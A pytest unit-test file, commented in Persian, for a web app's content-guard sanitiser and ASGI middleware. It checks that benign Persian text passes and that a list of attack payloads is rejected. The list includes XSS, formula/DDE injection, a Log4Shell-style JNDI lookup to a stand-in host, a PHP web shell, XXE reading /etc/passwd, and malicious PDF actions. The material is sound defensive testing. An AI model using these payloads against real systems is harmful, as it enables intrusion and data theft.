"""آزمون واحد نگهبان محتوا — بدون پایگاه داده و FastAPI اجرا می‌شود."""
import asyncio
import json
import sys
import zlib
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from app.core import content_guard as g  # noqa: E402

LEGIT = [
    "طرح توسعهٔ کارخانهٔ بسته‌بندی خرما — ظرفیت ۵۰۰ تن",
    "نرخ تورم ۴۵٪ و نرخ تنزیل ۲۵ درصد؛ دورهٔ بازگشت < ۴ سال",
    "‏متن با نشانهٔ RLM و نیم‌فاصله: می‌شود",          # U+200F و U+200C
    "‫متن کپی‌شده از Word با RLE‬",             # embedding — مجاز
    "-12,500,000", "+3.5", "-۲۵۰٬۰۰۰", "- فروش داخلی (۶۰٪)", "- Revenue (2025)",
    "Option A | Option B", "a < b and c > d", "email: ali@example.com", "@qortex_ir",
    "خط اول\nخط دوم\tستون", "UNION SELECT هم در متن عادی بی‌خطر است",
    "x" * 10_000,
]
ATTACKS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>",
    "<iframe src=//evil>", "javascript:alert(1)", "JaVaScRiPt :alert(1)", "data:text/html;base64,PHN",
    "=HYPERLINK(\"http://evil\",\"x\")", "=1+1", "  =cmd|' /C calc'!A0", "+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0", "-HYPERLINK(\"x\")", "${jndi:ldap://evil/a}", "<?php system($_GET[c]); ?>",
    "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">", "abc\x00def", "bell\x07", "file‮gnp.exe",
    "<style>body{display:none}</style>", "<form action=//evil>", "<meta http-equiv=refresh>",
]


@pytest.mark.parametrize("s", LEGIT)
def test_legit_text_passes(s):
    g.check_text(s, "f")


@pytest.mark.parametrize("s", ATTACKS)
def test_attacks_rejected(s):
    with pytest.raises(g.Rejected):
        g.check_text(s, "f")


def test_password_may_start_with_equals():
    g.check_json({"password": "=Abc123!x", "new_password": "+Sum(1)Aa!"})


def test_nested_json_and_keys():
    with pytest.raises(g.Rejected) as e:
        g.check_json({"lines": [{"note": "ok"}, {"note": "<script>"}]})
    assert "lines[1].note" in e.value.path
    with pytest.raises(g.Rejected):
        g.check_json({"<script>": 1})
    with pytest.raises(g.Rejected):
        g.check_json({"x": float("nan")})


def test_limits():
    with pytest.raises(g.Rejected):
        g.check_text("x" * (g.MAX_STRING + 1))
    deep = cur = {}
    for _ in range(g.MAX_DEPTH + 2):
        cur["a"] = {}
        cur = cur["a"]
    with pytest.raises(g.Rejected):
        g.check_json(deep)
    with pytest.raises(g.Rejected):
        g.check_json(list(range(g.MAX_ITEMS + 1)))


# ── میان‌افزار ASGI ──
def _run_mw(body: bytes, ctype="application/json", method="POST"):
    seen = {}

    async def app(scope, receive, send):
        msg = await receive()
        seen["body"] = msg["body"]
        await send({"type": "http.response.start", "status": 200, "headers": []})
        await send({"type": "http.response.body", "body": b"ok"})

    mw = g.ContentGuardMiddleware(app)
    out = []
    parts = [body[:5], body[5:]]

    async def receive():
        p = parts.pop(0)
        return {"type": "http.request", "body": p, "more_body": bool(parts)}

    async def send(m):
        out.append(m)

    scope = {"type": "http", "method": method, "path": "/api/v1/x",
             "headers": [(b"content-type", ctype.encode())]}
    asyncio.run(mw(scope, receive, send))
    return out[0]["status"], seen.get("body"), (out[1]["body"] if len(out) > 1 else b"")


def test_middleware_passes_and_replays_body():
    body = json.dumps({"title": "طرح خرما", "amount": 12}).encode()
    status, seen, _ = _run_mw(body)
    assert status == 200 and seen == body


def test_middleware_rejects_unsafe_with_field_path():
    status, seen, resp = _run_mw(json.dumps({"ticket": {"body": "<script>x</script>"}}).encode())
    assert status == 422 and seen is None
    assert "body.ticket.body" in json.loads(resp)["errors"][0]["field"]


def test_middleware_rejects_bad_json_and_ignores_multipart():
    assert _run_mw(b"{not json")[0] == 400
    assert _run_mw(b"--x\r\n<script>", ctype="multipart/form-data; boundary=x")[0] == 200


# ── فایل‌ها ──
def _pdf(extra: bytes = b"", stream: bytes = b"") -> bytes:
    s = zlib.compress(stream) if stream else b""
    return b"%PDF-1.7\n1 0 obj<< /Type /Catalog " + extra + b">>endobj\n2 0 obj<< /Length 9 /Filter /FlateDecode >>stream\n" + s + b"\nendstream\nendobj\n%%EOF"


def test_pdf_checks():
    g.check_file(_pdf(stream=b"BT /F1 12 Tf (Salam) Tj ET"), ".pdf")
    with pytest.raises(g.Rejected):
        g.check_file(_pdf(b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>"), ".pdf")
    with pytest.raises(g.Rejected):  # پنهان در جریان فشرده
        g.check_file(_pdf(stream=b"<< /S /Launch /F (cmd.exe) >>"), ".pdf")


def test_image_polyglot_and_csv():
    import os
    g.check_file(b"\x89PNG\r\n\x1a\n" + os.urandom(2_000_000), ".png")  # دادهٔ تصادفی نباید خطای مثبت بدهد
    with pytest.raises(g.Rejected):
        g.check_file(b"\xff\xd8\xff\xe0JFIF<script>alert(1)</script>", ".jpg")
    g.check_file("نام,مبلغ\nفروش,-1200\n".encode(), ".csv")
    with pytest.raises(g.Rejected):
        g.check_file("نام,مبلغ\nx,=HYPERLINK(\"http://e\")\n".encode(), ".csv")


def test_defuse_workbook():
    from openpyxl import Workbook, load_workbook
    import io
    wb = Workbook(); ws = wb.active
    ws["A1"] = "=HYPERLINK(\"http://evil\",\"click\")"; ws["A2"] = "متن"; ws["A3"] = 12
    assert g.defuse_workbook(wb) == 1
    buf = io.BytesIO(); wb.save(buf)
    ws2 = load_workbook(io.BytesIO(buf.getvalue())).active
    assert ws2["A1"].data_type == "s" and not str(ws2["A1"].value).startswith("=")
    assert ws2["A2"].value == "متن" and ws2["A3"].value == 12
